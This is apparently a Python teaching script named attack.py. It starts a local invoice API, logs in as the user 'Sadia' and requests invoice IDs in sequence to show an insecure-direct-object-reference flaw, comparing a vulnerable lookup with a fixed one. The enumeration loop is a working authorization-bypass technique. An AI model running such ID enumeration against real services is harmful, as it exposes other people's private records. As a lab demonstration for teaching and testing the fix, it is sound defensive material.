"""Log in as Sadia and count upwards. Starts its own copy of the API."""
import json
import sys
import threading
import urllib.error
import urllib.request

import app


def ask(port, invoice_id, token="token-sadia"):
    request = urllib.request.Request(
        f"http://127.0.0.1:{port}/invoices/{invoice_id}", headers={"Authorization": f"Bearer {token}"})
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            return response.status, json.load(response)
    except urllib.error.HTTPError as error:
        with error:
            return error.code, json.load(error)


def attack(find, show=print):
    """Ask for twelve invoices in a row. Returns how many were someone else's, and the server's log."""
    log, stolen = [], 0
    server = app.make_server(find, log)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        for invoice_id in range(1001, 1013):
            status, data = ask(server.server_port, invoice_id)
            show(f"{invoice_id} -> {status} {json.dumps(data)}")
            stolen += status == 200 and data["customer"] != "sadia"
    finally:
        server.shutdown()
        server.server_close()
    show(f"Read {stolen} invoices that belong to someone else")
    return stolen, log


if __name__ == "__main__":
    versions = {"vulnerable": app.find_vulnerable, "fixed": app.find_fixed}
    if len(sys.argv) != 2 or sys.argv[1] not in versions:
        raise SystemExit("Use: python3 attack.py vulnerable   or   python3 attack.py fixed")
    _, access_log = attack(versions[sys.argv[1]])
    with open("access.log", "w") as f:
        f.write("\n".join(access_log) + "\n")
    print("The server's log is in access.log")
